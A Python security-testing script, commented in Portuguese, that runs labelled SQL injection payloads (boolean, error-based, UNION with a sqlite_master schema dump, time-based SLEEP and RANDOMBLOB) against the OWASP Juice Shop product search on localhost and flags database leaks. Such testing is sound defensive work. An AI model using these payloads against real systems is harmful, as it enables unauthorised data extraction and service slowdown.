#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — WSTG-INPV-05
Alvo: OWASP Juice Shop (http://localhost:3000/rest/products/search?q=)
Objetivo: Testar o endpoint de busca de produtos cobrindo separadamente e rotulando
cada uma das 4 categorias de técnica de SQL Injection do WSTG-INPV-05:
  1. Boolean-based
  2. Error-based
  3. UNION-based
  4. Time-based / Blind
Verificando se a aplicação retorna resultados normais ou erro controlado sem expor
estrutura interna do banco (nomes de tabela/coluna, mensagem SQL).
"""

import time
import urllib.parse
import requests

BASE_URL = "http://localhost:3000"
SEARCH_ENDPOINT = f"{BASE_URL}/rest/products/search"
TIMEOUT = 10

DB_LEAK_SIGNATURES = [
    "sqlite_error",
    "sequelizedatabaseerror",
    "syntax error",
    "sqlite_master",
    "select * from",
    "products",
    "deletedat",
    "near \"",
]

WSTG_SEARCH_CATEGORIES = {
    "1. Boolean-based (WSTG-INPV-05)": [
        {"label": "Condição verdadeira com fechamento de parênteses/LIKE", "q": "apple')) OR 1=1--"},
        {"label": "Condição falsa com fechamento de parênteses/LIKE", "q": "apple')) AND 1=2--"},
        {"label": "Aspas simples com OR '1'='1", "q": "test' OR '1'='1"},
    ],
    "2. Error-based (WSTG-INPV-05)": [
        {"label": "Aspas simples desbalanceada", "q": "'"},
        {"label": "Fechamento duplo de parênteses inválido", "q": "'))"},
        {"label": "Subquery para tabela inexistente", "q": "')) AND (SELECT 1 FROM TabelaInexistente)--"},
    ],
    "3. UNION-based (WSTG-INPV-05)": [
        {"label": "UNION SELECT com número incorreto de colunas (teste de estrutura)", "q": "')) UNION SELECT 1,2,3--"},
        {
            "label": "UNION SELECT com 9 colunas consultando sqlite_master",
            "q": "nonexistent')) UNION SELECT id,tbl_name,sql,4,5,6,7,8,9 FROM sqlite_master--",
        },
    ],
    "4. Time-based / Blind (WSTG-INPV-05)": [
        {"label": "Função SLEEP em filtro de busca", "q": "apple')) AND SLEEP(3)--"},
        {
            "label": "Operação pesada RANDOMBLOB no SQLite",
            "q": "apple')) AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000/2))))--",
        },
    ],
}


def find_db_exposure(text: str) -> list[str]:
    lower = text.lower()
    found = []
    for sig in DB_LEAK_SIGNATURES:
        if sig in lower:
            found.append(sig)
    if "create table" in lower:
        found.append("CREATE TABLE DDL (esquema do banco exposto)")
    return found


def run_wstg_search_validation():
    print("=" * 78)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — WSTG-INPV-05 (Busca de Produtos /rest/products/search)")
    print("=" * 78)

    # Baseline com termo normal para saber quantos produtos existem normalmente
    baseline_count = 0
    try:
        base_resp = requests.get(SEARCH_ENDPOINT, params={"q": "apple"}, timeout=TIMEOUT)
        if base_resp.status_code == 200:
            baseline_count = len(base_resp.json().get("data", []))
            print(f"[Baseline] Busca normal por 'apple' retornou {baseline_count} produto(s) (HTTP 200).")
    except Exception as exc:
        print(f"[Baseline] Falha ao obter baseline: {exc}")

    report = {}

    for category, tests in WSTG_SEARCH_CATEGORIES.items():
        print(f"\n--- Categoria: {category} ---")
        cat_stats = {
            "total": len(tests),
            "controlled": 0,
            "anomalous": 0,
            "details": [],
        }

        for test in tests:
            q_val = test["q"]
            encoded_q = urllib.parse.quote(q_val, safe="")
            url = f"{SEARCH_ENDPOINT}?q={encoded_q}"
            start = time.time()
            try:
                resp = requests.get(url, timeout=TIMEOUT)
                elapsed = time.time() - start
                status = resp.status_code
                body = resp.text
            except requests.RequestException as exc:
                cat_stats["anomalous"] += 1
                cat_stats["details"].append(f"Exceção em '{test['label']}': {exc}")
                print(f"  • [{test['label']}] -> ERRO DE REDE: {exc}")
                continue

            exposures = find_db_exposure(body)
            data_items = []
            if status == 200:
                try:
                    data_items = resp.json().get("data", [])
                except Exception:
                    pass

            is_boolean_dump = (
                "boolean-based" in category.lower()
                and status == 200
                and baseline_count > 0
                and len(data_items) > baseline_count * 3
            )
            is_schema_dump = "CREATE TABLE DDL (esquema do banco exposto)" in exposures
            is_error_leak = status >= 500 or any(
                s in exposures for s in ["sqlite_error", "sequelizedatabaseerror", "syntax error", "select * from"]
            )
            is_delay = elapsed >= 2.0

            if is_schema_dump or is_error_leak or is_boolean_dump or is_delay:
                cat_stats["anomalous"] += 1
                reasons = []
                if is_error_leak:
                    reasons.append(f"Erro SQL/500 exposto (HTTP {status}, assinaturas={exposures})")
                if is_schema_dump:
                    reasons.append("Esquema de tabelas (CREATE TABLE / sqlite_master) retornado na resposta JSON")
                if is_boolean_dump:
                    reasons.append(f"Alteração lógica da query confirmada ({len(data_items)} registros retornados vs {baseline_count} no baseline)")
                if is_delay:
                    reasons.append(f"Atraso de processamento observado ({elapsed:.2f}s)")
                verdict = "FALHA DE CONTROLE: " + "; ".join(reasons)
                cat_stats["details"].append(f"[{test['label']}] {verdict}")
            else:
                cat_stats["controlled"] += 1
                verdict = f"OK (HTTP {status}, {len(data_items)} itens, sem vazamento de estrutura interna)"

            print(f"  • [{test['label']}]")
            print(f"    Termo q : {q_val!r}")
            print(f"    Status  : HTTP {status} | Tempo: {elapsed:.3f}s | Itens: {len(data_items)}")
            print(f"    Análise : {verdict}")

        report[category] = cat_stats

    print("\n" + "=" * 78)
    print("RELATÓRIO POR CATEGORIA (WSTG-INPV-05 — /rest/products/search)")
    print("=" * 78)
    for category, stats in report.items():
        state = "VULNERÁVEL" if stats["anomalous"] > 0 else "SEGURO / CONTROLADO"
        print(f"\n[{category}] -> {state} (Controlados: {stats['controlled']}/{stats['total']}, Anômalos: {stats['anomalous']}/{stats['total']})")
        for detail in stats["details"]:
            print(f"  - {detail}")
    print("=" * 78)


if __name__ == "__main__":
    run_wstg_search_validation()
